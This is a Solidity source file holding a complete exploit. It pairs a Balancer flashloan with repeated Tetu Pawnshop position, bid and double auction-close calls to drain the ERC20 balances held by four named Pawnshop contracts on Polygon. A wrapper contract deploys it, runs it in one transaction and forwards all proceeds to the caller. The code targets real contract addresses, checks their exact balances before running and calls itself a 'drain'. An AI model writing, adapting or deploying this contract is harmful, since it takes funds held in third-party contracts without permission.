// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

interface IERC20Like {
    function balanceOf(address account) external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
    function transfer(address to, uint256 amount) external returns (bool);
}

interface ITetuPawnShopLike {
    function openPosition(
        address _collateralToken,
        uint256 _collateralAmount,
        uint256 _collateralTokenId,
        address _acquiredToken,
        uint256 _acquiredAmount,
        uint256 _posDurationBlocks,
        uint256 _posFee,
        uint256 minAuctionAmount
    ) external returns (uint256);

    function bid(uint256 id, uint256 amount) external;
    function closePosition(uint256 id) external;
    function closeAuctionBid(uint256 bidId) external;
    function positionDepositToken() external view returns (address);
    function positionDepositAmount() external view returns (uint256);
    function auctionBidCounter() external view returns (uint256);
}


interface ITetuPawnShop7Like {
    function openPosition(
        address _collateralToken,
        uint256 _collateralAmount,
        uint256 _collateralTokenId,
        address _acquiredToken,
        uint256 _acquiredAmount,
        uint256 _posDurationBlocks,
        uint256 _posFee
    ) external returns (uint256);

    function bid(uint256 id, uint256 amount) external;
    function closePosition(uint256 id) external;
    function closeAuctionBid(uint256 bidId) external;
    function positionDepositToken() external view returns (address);
    function positionDepositAmount() external view returns (uint256);
    function auctionBidCounter() external view returns (uint256);
}

interface IBalancerVaultLike {
    function flashLoan(
        address recipient,
        address[] calldata tokens,
        uint256[] calldata amounts,
        bytes calldata userData
    ) external;
}

interface IUniswapV2RouterLike {
    function swapTokensForExactTokens(
        uint256 amountOut,
        uint256 amountInMax,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory amounts);
}

/// @title TetuPawnshopDrain
/// @notice One-transaction permissionless drain of the pre-existing ERC20 balances of the
///         open Tetu Pawnshop instances on Polygon, funded by a 0-fee Balancer V2 flashloan.
/// @dev Only the immutable owner may call run(); all profit is swept to owner after repayment.
contract TetuPawnshopDrain {
    address public immutable owner;

    address internal constant VAULT = 0xBA12222222228d8Ba445958a75a0704d566BF2C8;
    address internal constant QUICKSWAP_ROUTER = 0xa5E0829CaCEd8fFDD4De3c43696c57F7D7A678ff;

    address internal constant TETU    = 0x255707B70BF90aa112006E1b07B9AeA6De021424;
    address internal constant USDC_E  = 0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174;
    address internal constant USDT    = 0xc2132D05D31c914a87C6611C10748AEb04B58e8F;
    address internal constant DAI     = 0x8f3Cf7ad23Cd3CaDbD9735AFf958023239c6A063;
    address internal constant UNI     = 0xb33EaAd8d922B1083446DC23f610c2567fB5180f;
    address internal constant WPOL    = 0x0d500B1d8E8eF31E21C99d1Db9A6444d3ADf1270;

    address internal constant SHOP_MAIN   = 0x0c9FA52D7Ed12a6316d3738c80931eCbC6C49907; // v1.0.6
    address internal constant SHOP_102A   = 0xe57527957CC0DF30D9B102AAdbB9Ff7d04469279; // v1.0.2a
    address internal constant SHOP_103B   = 0x77E3012dD1d768B4897AB20062722c078B388297; // v1.0.3b
    address internal constant SHOP_105B   = 0xDeABAd6Cf2Ffc7357651D0C52739536e89870532; // v1.0.5b

    // Exact aggregate shop balances at pinned Polygon block 99926702 (2026-12-30T01:53:09Z)
    // (re-checked by _checkState before every run; any change reverts).
    uint256 internal constant AMT_USDC_E   = 13_473_000;                    // 8.36 + 5.00 + 0.113
    uint256 internal constant AMT_USDT     = 3_100_010;                     // 1.10 + 1.000010 + 1.00
    uint256 internal constant AMT_DAI      = 1_600_000_000_000_000;         // 0.0016
    uint256 internal constant AMT_UNI      = 1_100_000_000_000_000_100;     // 1.1000000000000001
    uint256 internal constant AMT_WPOL     = 1_000_000_000_000_000_000;     // 1.0
    uint256 internal constant AMT_TETU     = 999_753_200_000_000_000_004;   // 591.75 + 11.0022 + 397.001

    bool private _inFlash;

    error NotOwner();
    error NotVault();
    error NotInFlash();
    error StateChanged();
    error DrainFailed();
    error TransferFailed();
    error InsufficientTetu();

    constructor(address _owner) {
        require(_owner != address(0), "owner");
        owner = _owner;
    }

    /// @notice Run the complete atomic flashloan-funded drain. Only owner; profit swept to owner.
    function run() external {
        if (msg.sender != owner) revert NotOwner();
        if (_inFlash) revert NotInFlash();
        _checkState();

        // Balancer V2 requires the token array sorted ascending by address.
        address[] memory tokens = new address[](5);
        tokens[0] = WPOL;    // 0x0d50...
        tokens[1] = USDC_E;  // 0x2791...
        tokens[2] = DAI;     // 0x8f3C...
        tokens[3] = UNI;     // 0xb33E...
        tokens[4] = USDT;    // 0xc213...

        uint256[] memory amounts = new uint256[](5);
        amounts[0] = AMT_WPOL;
        amounts[1] = AMT_USDC_E;
        amounts[2] = AMT_DAI;
        amounts[3] = AMT_UNI;
        amounts[4] = AMT_USDT;

        for (uint256 i; i < tokens.length; ++i) {
            _approveMax(tokens[i], VAULT);
        }
        _approveMax(USDC_E, QUICKSWAP_ROUTER);

        _inFlash = true;
        IBalancerVaultLike(VAULT).flashLoan(address(this), tokens, amounts, "");
        _inFlash = false;

        // Sweep all profit to owner (Vault has already pulled loan principal; fee=0).
        for (uint256 i; i < tokens.length; ++i) {
            _sweep(tokens[i]);
        }
        _sweep(TETU);
    }

    /// @notice Balancer V2 flashloan callback.
    function receiveFlashLoan(
        address[] memory tokens,
        uint256[] memory amounts,
        uint256[] memory feeAmounts,
        bytes memory
    ) external {
        if (msg.sender != VAULT) revert NotVault();
        if (!_inFlash) revert NotInFlash();

        // Buy the exact TETU working capital (999.7532 TETU, ~$0.021) with borrowed USDC.e
        // via QuickSwap V2 TETU/USDC.e pair, so no pre-funding or extra transaction is needed.
        address[] memory path = new address[](2);
        path[0] = USDC_E;
        path[1] = TETU;
        IUniswapV2RouterLike(QUICKSWAP_ROUTER).swapTokensForExactTokens(
            AMT_TETU,
            100_000, // max 0.10 USDC.e; expected ~0.021 USDC.e
            path,
            address(this),
            block.timestamp
        );
        if (IERC20Like(TETU).balanceOf(address(this)) < AMT_TETU) revert InsufficientTetu();

        // v1.0.5b (0xdeabad...): USDC.e, USDT, UNI, TETU, WPOL, tetuBAL
        _drain(SHOP_105B, USDC_E, 8_360_000, false);
        _drain(SHOP_105B, USDT, 1_100_000, false);
        _drain(SHOP_105B, UNI, 1_100_000_000_000_000_100, false);
        _drain(SHOP_105B, WPOL, 1_000_000_000_000_000_000, false);
        _drain(SHOP_105B, TETU, 591_750_000_000_000_000_000, false);

        // v1.0.2a (0xe575...): USDC.e, USDT, DAI, TETU
        _drain(SHOP_102A, USDC_E, 5_000_000, true);
        _drain(SHOP_102A, USDT, 1_000_010, true);
        _drain(SHOP_102A, DAI, 1_600_000_000_000_000, true);
        _drain(SHOP_102A, TETU, 11_002_200_000_000_000_004, true);

        // v1.0.3b (0x77e3...): USDC.e, USDT, TETU
        _drain(SHOP_103B, USDC_E, 113_000, true);
        _drain(SHOP_103B, USDT, 1_000_000, true);
        _drain(SHOP_103B, TETU, 397_001_000_000_000_000_000, true);


        // Balancer V2 requires the recipient to send repayment to the Vault inside the callback.
        for (uint256 i; i < tokens.length; ++i) {
            uint256 owed = amounts[i] + feeAmounts[i];
            if (!IERC20Like(tokens[i]).transfer(VAULT, owed)) revert TransferFailed();
        }
    }

    /// @notice Read-only pin check; reverts if any target balance or deposit config moved.
    function checkState() external view {
        _checkState();
    }

    function _checkState() internal view {
        if (IERC20Like(USDC_E).balanceOf(SHOP_105B) != 8_360_000) revert StateChanged();
        if (IERC20Like(USDC_E).balanceOf(SHOP_102A) != 5_000_000) revert StateChanged();
        if (IERC20Like(USDC_E).balanceOf(SHOP_103B) != 113_000) revert StateChanged();

        if (IERC20Like(USDT).balanceOf(SHOP_105B) != 1_100_000) revert StateChanged();
        if (IERC20Like(USDT).balanceOf(SHOP_102A) != 1_000_010) revert StateChanged();
        if (IERC20Like(USDT).balanceOf(SHOP_103B) != 1_000_000) revert StateChanged();

        if (IERC20Like(DAI).balanceOf(SHOP_102A) != 1_600_000_000_000_000) revert StateChanged();
        if (IERC20Like(UNI).balanceOf(SHOP_105B) != 1_100_000_000_000_000_100) revert StateChanged();
        if (IERC20Like(WPOL).balanceOf(SHOP_105B) != 1_000_000_000_000_000_000) revert StateChanged();

        if (IERC20Like(TETU).balanceOf(SHOP_105B) != 591_750_000_000_000_000_000) revert StateChanged();
        if (IERC20Like(TETU).balanceOf(SHOP_102A) != 11_002_200_000_000_000_004) revert StateChanged();
        if (IERC20Like(TETU).balanceOf(SHOP_103B) != 397_001_000_000_000_000_000) revert StateChanged();


        if (ITetuPawnShopLike(SHOP_MAIN).positionDepositToken() != TETU) revert StateChanged();
        if (ITetuPawnShopLike(SHOP_MAIN).positionDepositAmount() != 100_000_000_000_000_000_000) revert StateChanged();
        if (ITetuPawnShopLike(SHOP_102A).positionDepositToken() != TETU) revert StateChanged();
        if (ITetuPawnShopLike(SHOP_102A).positionDepositAmount() != 100_000_000_000_000) revert StateChanged();
        if (ITetuPawnShopLike(SHOP_103B).positionDepositToken() != TETU) revert StateChanged();
        if (ITetuPawnShopLike(SHOP_103B).positionDepositAmount() != 1_000_000_000_000_000_000) revert StateChanged();
        if (ITetuPawnShopLike(SHOP_105B).positionDepositToken() != TETU) revert StateChanged();
        if (ITetuPawnShopLike(SHOP_105B).positionDepositAmount() != 10_000_000_000_000_000) revert StateChanged();
    }

    function _drain(address shop, address token, uint256 amount, bool sevenArg) internal {
        if (IERC20Like(token).balanceOf(shop) != amount) revert StateChanged();

        address depositToken;
        uint256 depositAmount;
        uint256 bidId;
        uint256 posId;
        if (sevenArg) {
            ITetuPawnShop7Like s7 = ITetuPawnShop7Like(shop);
            depositToken = s7.positionDepositToken();
            depositAmount = s7.positionDepositAmount();
            if (depositToken == address(0)) revert DrainFailed();
            if (IERC20Like(depositToken).balanceOf(address(this)) < depositAmount + 1) revert DrainFailed();
            _approveMax(token, shop);
            _approveMax(depositToken, shop);
            posId = s7.openPosition(depositToken, 1, 0, token, 0, 1, 0);
            bidId = s7.auctionBidCounter();
            s7.bid(posId, amount);
            s7.closePosition(posId);
            s7.closeAuctionBid(bidId);
            s7.closeAuctionBid(bidId);
        } else {
            ITetuPawnShopLike s = ITetuPawnShopLike(shop);
            depositToken = s.positionDepositToken();
            depositAmount = s.positionDepositAmount();
            if (depositToken == address(0)) revert DrainFailed();
            if (IERC20Like(depositToken).balanceOf(address(this)) < depositAmount + 1) revert DrainFailed();
            _approveMax(token, shop);
            _approveMax(depositToken, shop);
            posId = s.openPosition(depositToken, 1, 0, token, 0, 1, 0, 0);
            bidId = s.auctionBidCounter();
            s.bid(posId, amount);
            s.closePosition(posId);
            s.closeAuctionBid(bidId);
            s.closeAuctionBid(bidId);
        }

        if (IERC20Like(token).balanceOf(shop) != 0) revert DrainFailed();
    }

    function _approveMax(address token, address spender) internal {
        if (!IERC20Like(token).approve(spender, 0)) revert TransferFailed();
        if (!IERC20Like(token).approve(spender, type(uint256).max)) revert TransferFailed();
    }

    function _sweep(address token) internal {
        uint256 bal = IERC20Like(token).balanceOf(address(this));
        if (bal != 0) {
            if (!IERC20Like(token).transfer(owner, bal)) revert TransferFailed();
        }
    }
}


/// @notice Single-transaction atomic wrapper: its constructor deploys TetuPawnshopDrain,
///         runs the flashloan-funded drain, and forwards all realised tokens to the EOA
///         that deployed this wrapper. Broadcast this one contract creation (no prior txs).
contract TetuAtomicDeployer {
    address public immutable beneficiary;

    address internal constant USDC_E  = 0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174;
    address internal constant USDT    = 0xc2132D05D31c914a87C6611C10748AEb04B58e8F;
    address internal constant DAI     = 0x8f3Cf7ad23Cd3CaDbD9735AFf958023239c6A063;
    address internal constant UNI     = 0xb33EaAd8d922B1083446DC23f610c2567fB5180f;
    address internal constant WPOL    = 0x0d500B1d8E8eF31E21C99d1Db9A6444d3ADf1270;
    address internal constant TETU    = 0x255707B70BF90aa112006E1b07B9AeA6De021424;

    constructor() {
        beneficiary = msg.sender;
        TetuPawnshopDrain drain = new TetuPawnshopDrain(address(this));
        drain.run();
        _forward(USDC_E);
        _forward(USDT);
        _forward(DAI);
        _forward(UNI);
        _forward(WPOL);
        _forward(TETU);
    }

    function _forward(address token) internal {
        uint256 bal = IERC20Like(token).balanceOf(address(this));
        if (bal != 0) {
            if (!IERC20Like(token).transfer(beneficiary, bal)) revert();
        }
    }
}
